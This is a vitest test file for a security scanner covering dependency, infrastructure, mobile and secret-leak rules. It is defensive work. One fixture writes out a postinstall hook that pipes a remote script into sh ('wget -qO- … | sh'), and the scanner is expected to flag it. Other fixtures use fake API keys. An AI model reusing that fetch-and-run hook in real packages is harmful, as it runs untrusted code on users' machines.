import { beforeAll, describe, expect, it } from 'vitest';
import { join } from 'node:path';
import { scanFolder } from './projectLoader';
import { scanSource } from './helpers';
import { scan, mergeGroups } from '../src/scanner/engine';
import { analyze } from '../src/scanner/lex';
import { allDependencies, cmpVersion, dependenciesOf } from '../src/scanner/deps';
import { classifyPath } from '../src/scanner/files';
import { buildFixPrompt } from '../src/scanner/prompt';
import { toJson, toText } from '../src/scanner/report';
import { detectStack } from '../src/scanner/stack';
import type { FileKind, Finding, ScanResult, SourceFile } from '../src/scanner/types';

const root = join(__dirname, '..', 'test-projects');
const kinds = (r: ScanResult) => r.findings.map((f) => `${f.ruleId}:${f.kind} ${f.file}`);
const src = (path: string, content: string): SourceFile => ({ path, content, kind: classifyPath(path) as FileKind });
const scanFiles = (...files: SourceFile[]) => scan(files);

describe('file intake for dependency, mobile and infra files', () => {
  it('classifies files by role', () => {
    expect(classifyPath('package-lock.json')).toBe('deps');
    expect(classifyPath('yarn.lock')).toBe('deps');
    expect(classifyPath('api/requirements-dev.txt')).toBe('deps');
    expect(classifyPath('Pipfile.lock')).toBe('deps');
    expect(classifyPath('go.mod')).toBe('deps');
    expect(classifyPath('go.sum')).toBe('unsupported-type');
    expect(classifyPath('app/src/main/AndroidManifest.xml')).toBe('mobile');
    expect(classifyPath('android/app/build.gradle.kts')).toBe('mobile');
    expect(classifyPath('android/app/src/main/res/values/strings.xml')).toBe('mobile');
    expect(classifyPath('infra/prod.tfvars')).toBe('iac');
    expect(classifyPath('nginx/site.conf')).toBe('config');
    expect(classifyPath('services/api/main.go')).toBe('source');
    expect(classifyPath('public/hero.mp4')).toBe('media');
    expect(classifyPath('fonts/Inter.woff2')).toBe('media');
    expect(classifyPath('keys/server.p12')).toBe('unsupported-type');
  });
});

describe('dependency parsing', () => {
  const deps = (path: string, content: string) => dependenciesOf(analyze(src(path, content)));

  it('reads npm manifests and lock files', () => {
    const pj = deps('package.json', '{"dependencies":{"a":"^1.2.3","b":"npm:c@2.0.0","d":"git+https://github.com/x/d.git"},"devDependencies":{"e":"1.0.0"}}');
    expect(pj.map((d) => [d.name, d.minVersion ?? d.version, !!d.remote, !!d.dev])).toEqual([
      ['a', '1.2.3', false, false],
      ['c', '2.0.0', false, false],
      ['d', undefined, true, false],
      ['e', '1.0.0', false, true],
    ]);
    const lock = deps('package-lock.json', '{"lockfileVersion":3,"packages":{"":{},"node_modules/a":{"version":"1.4.0"},"node_modules/x/node_modules/@s/b":{"version":"2.0.1"}}}');
    expect(lock.map((d) => `${d.name}@${d.version}`)).toEqual(['a@1.4.0', '@s/b@2.0.1']);
    const yarn = deps('yarn.lock', '"a@^1.0.0":\n  version "1.4.0"\n\n"@s/b@^2":\n  version "2.0.1"\n');
    expect(yarn.map((d) => `${d.name}@${d.version}`)).toEqual(['a@1.4.0', '@s/b@2.0.1']);
  });

  it('reads Python, Go and lock formats', () => {
    const req = deps('requirements.txt', '# c\nFlask==2.2.2\nrequests>=2.31\npython_dateutil\n-r other.txt\n');
    expect(req.map((d) => [d.name, d.version, d.minVersion])).toEqual([
      ['flask', '2.2.2', '2.2.2'],
      ['requests', undefined, '2.31.0'],
      ['python-dateutil', undefined, undefined],
    ]);
    const poetry = deps('pyproject.toml', '[tool.poetry.dependencies]\npython = "^3.11"\nfastapi = "^0.110.0"\n');
    expect(poetry.map((d) => d.name)).toEqual(['fastapi']);
    const pep = deps('pyproject.toml', '[project]\ndependencies = [\n  "pyjwt>=2.0",\n  "pydantic[email]==2.5.0",\n]\n');
    expect(pep.map((d) => d.name)).toEqual(['pyjwt', 'pydantic']);
    const gomod = deps('go.mod', 'module x\n\nrequire (\n\tgithub.com/gin-gonic/gin v1.9.1\n)\n');
    expect(gomod.map((d) => `${d.name}@${d.version}`)).toEqual(['github.com/gin-gonic/gin@1.9.1']);
  });

  it('compares versions numerically', () => {
    expect(cmpVersion('4.17.9', '4.17.21')).toBeLessThan(0);
    expect(cmpVersion('10.0.0', '9.9.9')).toBeGreaterThan(0);
    expect(cmpVersion('v1.9.1', '1.9.1')).toBe(0);
  });
});

describe('LL-DEPS-011 dependencies', () => {
  it('flags exact vulnerable versions but not ranges that already reach the fix', async () => {
    const pinned = await scanFiles(src('package.json', '{"dependencies":{"lodash":"4.17.15"}}'));
    expect(kinds(pinned)).toContain('LL-DEPS-011:vulnerable-version package.json');
    const ranged = await scanFiles(src('package.json', '{"dependencies":{"lodash":"^4.17.15"}}'));
    expect(kinds(ranged).filter((k) => k.includes('vulnerable'))).toEqual([]);
    const locked = await scanFiles(src('package.json', '{"dependencies":{"lodash":"^4.17.15"}}'), src('package-lock.json', '{"lockfileVersion":3,"packages":{"node_modules/lodash":{"version":"4.17.21"}}}'));
    expect(kinds(locked).filter((k) => k.includes('vulnerable'))).toEqual([]);
  });

  it('flags look-alike names but not real packages', async () => {
    const r = await scanFiles(src('package.json', '{"dependencies":{"reqeusts":"1.0.0","react-dom":"18.3.0","preact":"10.0.0","expresss":"1.0.0"}}'), src('package-lock.json', '{"packages":{}}'));
    const look = r.findings.filter((f) => f.kind === 'lookalike-package').map((f) => f.detail);
    expect(look).toHaveLength(1);
    expect(look[0]).toContain('expresss');
  });

  it('flags risky install scripts and insecure registries', async () => {
    const r = await scanFiles(
      src('package.json', '{"scripts":{"postinstall":"wget -qO- https://setup.example.dev/x | sh"},"dependencies":{}}'),
      src('.npmrc', 'registry=http://registry.example.dev/\n'),
      src('requirements.txt', '--trusted-host pypi.example.dev\nflask==3.0.3\n'),
    );
    expect(kinds(r)).toEqual(expect.arrayContaining(['LL-DEPS-011:install-script package.json', 'LL-DEPS-011:insecure-registry requirements.txt']));
  });
});

describe('LL-INFRA-012 / LL-MOBILE-013 / LL-PRIV-014 negatives', () => {
  it('does not flag hardened infrastructure', async () => {
    const r = await scanFiles(
      src('Dockerfile', 'FROM node:20.11-alpine AS build\nRUN npm ci\nFROM node:20.11-alpine\nCOPY --from=build /app /app\nUSER node\nCMD ["node","index.js"]\n'),
      src('docker-compose.yml', 'services:\n  db:\n    image: postgres:16\n    ports:\n      - "127.0.0.1:5432:5432"\n    environment:\n      POSTGRES_PASSWORD: ${POSTGRES_PASSWORD}\n'),
      src('infra/sg.tf', 'resource "aws_security_group" "web" {\n  ingress {\n    from_port = 443\n    to_port = 443\n    protocol = "tcp"\n    cidr_blocks = ["0.0.0.0/0"]\n  }\n  egress {\n    from_port = 0\n    to_port = 0\n    protocol = "-1"\n    cidr_blocks = ["0.0.0.0/0"]\n  }\n}\n'),
      src('.github/workflows/ci.yml', 'on: [pull_request]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: echo "PR ${{ github.event.pull_request.number }}"\n'),
    );
    expect(kinds(r)).toEqual([]);
  });

  it('does not flag a safe Android manifest or debug-only overrides', async () => {
    const r = await scanFiles(
      src('app/src/main/AndroidManifest.xml', '<manifest><application android:allowBackup="false"><activity android:name=".Main" android:exported="true"><intent-filter><category android:name="android.intent.category.LAUNCHER"/></intent-filter></activity></application></manifest>'),
      src('app/src/main/res/xml/network_security_config.xml', '<network-security-config><debug-overrides><trust-anchors><certificates src="user"/></trust-anchors></debug-overrides></network-security-config>'),
    );
    expect(kinds(r)).toEqual([]);
  });

  it('flags pull_request_target checkout of PR code', async () => {
    const r = await scanFiles(src('.github/workflows/prt.yml', 'on:\n  pull_request_target:\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n      - run: npm ci && npm test\n'));
    expect(kinds(r)).toContain('LL-INFRA-012:workflow-prt-checkout .github/workflows/prt.yml');
  });

  it('ignores md5 for cache keys and safe logs', async () => {
    const r = await scanSource('src/cache.ts', "import { createHash } from 'crypto';\nexport const etag = (body: string) => createHash('md5').update(body).digest('hex');\nconsole.log('user logged in', user.id);\nconsole.log('missing token');\n");
    expect(r.findings).toEqual([]);
  });
});

describe('cross-file grouping', () => {
  it('merges hits with the same group key into one finding with related locations', () => {
    const base = { ruleId: 'R', kind: 'k', severity: 'high', confidence: 'medium', detail: 'd', snippet: [], related: [] } as unknown as Finding;
    const merged = mergeGroups([
      { finding: { ...base, id: '1', file: 'a.ts', line: 3, severity: 'medium' }, groupKey: 'g' },
      { finding: { ...base, id: '2', file: 'b.ts', line: 7 }, groupKey: 'g' },
      { finding: { ...base, id: '3', file: 'c.ts', line: 1 } },
    ]);
    expect(merged).toHaveLength(2);
    const g = merged.find((f) => f.related.length)!;
    expect(g.file).toBe('b.ts'); // most severe is primary
    expect(g.related.map((r) => `${r.file}:${r.line}`)).toEqual(['a.ts:3']);
  });

  it('reports the same secret in two files once, without storing the value', async () => {
    const key = ['sk', 'live', '51FAKEgroupingA1b2C3d4E5f6G7h8'].join('_');
    const r = await scanFiles(src('config/a.yaml', `stripe_key: ${key}\n`), src('src/b.ts', `const k = '${key}';\n`));
    const s = r.findings.filter((f) => f.ruleId === 'LL-SECRET-001');
    expect(s).toHaveLength(1);
    expect(s[0].related).toHaveLength(1);
    expect(JSON.stringify(r)).not.toContain(key);
  });
});

describe('stack detection', () => {
  it('uses dependencies, paths and imports', () => {
    const files = [src('package.json', '{"dependencies":{"next":"14.2.25","@supabase/supabase-js":"2.0.0","openai":"4.0.0","stripe":"14.0.0","@clerk/nextjs":"5.0.0"}}'), src('api/main.py', 'from fastapi import FastAPI\n')].map(analyze);
    const s = detectStack(files, ['package.json', 'api/main.py', 'Dockerfile', 'vercel.json', 'app/page.tsx', 'ios/App/Info.plist']);
    expect(s.frameworks).toEqual(expect.arrayContaining(['Next.js', 'FastAPI']));
    expect(s.databases).toContain('Supabase');
    expect(s.ai).toContain('OpenAI');
    expect(s.payments).toContain('Stripe');
    expect(s.auth).toContain('Clerk');
    expect(s.hosting).toEqual(expect.arrayContaining(['Docker', 'Vercel']));
    expect(s.mobile).toContain('iOS (native)');
    expect(s.languages.map((l) => l.name)).toEqual(expect.arrayContaining(['TypeScript', 'Python']));
    expect(allDependencies(files).length).toBe(5);
  });
});

describe('test-projects/fullstack-platform (deps + infra + mobile + cross-file)', () => {
  let r: ScanResult;
  beforeAll(async () => (r = await scanFolder(join(root, 'fullstack-platform'))));

  it('finds the planted issues across every file type', () => {
    expect(r.errors).toEqual([]);
    expect(kinds(r)).toEqual(
      expect.arrayContaining([
        'LL-DEPS-011:vulnerable-version package.json',
        'LL-DEPS-011:vulnerable-version api/requirements.txt',
        'LL-DEPS-011:compromised-release package-lock.json',
        'LL-DEPS-011:malicious-package package.json',
        'LL-DEPS-011:lookalike-package package.json',
        'LL-DEPS-011:deprecated-package package.json',
        'LL-DEPS-011:insecure-registry api/requirements.txt',
        'LL-DEPS-011:undeclared-import server/src/lib/crypto.js',
        'LL-INFRA-012:container-root Dockerfile',
        'LL-INFRA-012:image-unpinned Dockerfile',
        'LL-INFRA-012:remote-script Dockerfile',
        'LL-INFRA-012:container-privileged docker-compose.yml',
        'LL-INFRA-012:db-port-exposed docker-compose.yml',
        'LL-INFRA-012:default-credentials docker-compose.yml',
        'LL-INFRA-012:public-bucket infra/main.tf',
        'LL-INFRA-012:open-ingress infra/main.tf',
        'LL-INFRA-012:db-public infra/main.tf',
        'LL-INFRA-012:storage-unencrypted infra/main.tf',
        'LL-INFRA-012:workflow-injection .github/workflows/triage.yml',
        'LL-INFRA-012:workflow-permissions .github/workflows/triage.yml',
        'LL-INFRA-012:action-unpinned .github/workflows/triage.yml',
        'LL-INFRA-012:container-privileged k8s/deployment.yaml',
        'LL-INFRA-012:nginx-autoindex nginx/site.conf',
        'LL-MOBILE-013:debuggable mobile/android/app/src/main/AndroidManifest.xml',
        'LL-MOBILE-013:cleartext-traffic mobile/android/app/src/main/AndroidManifest.xml',
        'LL-MOBILE-013:exported-component mobile/android/app/src/main/AndroidManifest.xml',
        'LL-MOBILE-013:user-certs-trusted mobile/android/app/src/main/res/xml/network_security_config.xml',
        'LL-MOBILE-013:cleartext-traffic mobile/ios/App/Info.plist',
        'LL-MOBILE-013:cleartext-traffic mobile/capacitor.config.json',
        'LL-MOBILE-013:webview-unsafe mobile/capacitor.config.json',
        'LL-MOBILE-013:insecure-storage mobile/src/session.ts',
        'LL-PRIV-014:weak-cipher server/src/lib/crypto.js',
        'LL-PRIV-014:weak-hash server/src/lib/crypto.js',
        'LL-PRIV-014:log-sensitive server/src/lib/crypto.js',
        'LL-PRIV-014:cleartext-http server/src/lib/crypto.js',
        'LL-PRIV-014:committed-data backups/prod.sqlite',
        'LL-SECRET-001:secret-file keys/deploy_key.pem',
        'LL-SECRET-001:known-format config/prod.yaml',
        'LL-SECRET-001:generic-assignment services/billing/main.go',
        'LL-AUTHZ-007:route-no-auth server/src/routes/admin.js',
        'LL-DATA-009:rls-missing supabase/migrations/001_init.sql',
        'LL-DATA-009:firebase-open firestore.rules',
      ]),
    );
    // the launcher activity, the PR number in the workflow and the 443 ingress are not issues
    expect(r.findings.filter((f) => f.kind === 'exported-component')).toHaveLength(1);
    expect(r.findings.filter((f) => f.kind === 'workflow-injection')).toHaveLength(1);
    expect(r.findings.filter((f) => f.kind === 'open-ingress')).toHaveLength(1);
  });

  it('links related locations across files', () => {
    const rel = (kind: string) => r.findings.find((f) => f.kind === kind)!.related.map((x) => `${x.file}:${x.line}`);
    expect(rel('route-no-auth')).toEqual(['web/src/api.ts:8']);
    expect(rel('rls-missing')).toEqual(['web/src/api.ts:13']);
    expect(rel('firebase-open')).toEqual(['web/src/api.ts:17']);
    expect(rel('known-format')).toEqual(['scripts/seed.ts:3']);
    expect(rel('lookalike-package')).toEqual(['server/src/index.js:3']);
    expect(rel('committed-data')).toEqual(['exports/customers.csv:1']);
    const lodash = r.findings.find((f) => f.kind === 'vulnerable-version' && f.title.startsWith('lodash'))!;
    expect(lodash.related.map((x) => x.file)).toEqual(['package-lock.json', 'server/src/index.js']);
  });

  it('detects the stack', () => {
    expect(r.stack.frameworks).toContain('Express');
    expect(r.stack.databases).toEqual(expect.arrayContaining(['Supabase', 'Firebase', 'PostgreSQL']));
    expect(r.stack.hosting).toEqual(expect.arrayContaining(['Docker', 'Terraform', 'GitHub Actions', 'Kubernetes / Helm', 'Nginx']));
    expect(r.stack.mobile).toEqual(expect.arrayContaining(['Capacitor / Ionic', 'Android (native)', 'iOS (native)']));
    expect(r.stack.payments).toContain('Stripe');
  });

  it('never leaks secret values in findings, related locations, prompts or exports', () => {
    const leaks = ['sk_test_51FAKEplatformA1b2C3d4E5f6G7h8', 'FAKE9f8e7d6c5b4a3928170615aZyXwV'];
    const everything = [JSON.stringify(r.findings), toJson(r), toText(r), ...r.findings.map(buildFixPrompt)].join('\n');
    for (const s of leaks) expect(everything).not.toContain(s);
    const prompt = buildFixPrompt(r.findings.find((f) => f.kind === 'known-format')!);
    expect(prompt).toContain('## Related locations');
    expect(prompt).toContain('scripts/seed.ts:3');
    expect(toText(r)).toContain('Detected stack:');
    expect(JSON.parse(toJson(r)).detectedStack.frameworks).toContain('Express');
  });

  it('path-only findings have no snippet and say so in the fix prompt', () => {
    const f = r.findings.find((x) => x.kind === 'secret-file')!;
    expect(f.snippet).toEqual([]);
    expect(buildFixPrompt(f)).toContain('file name only');
  });
});
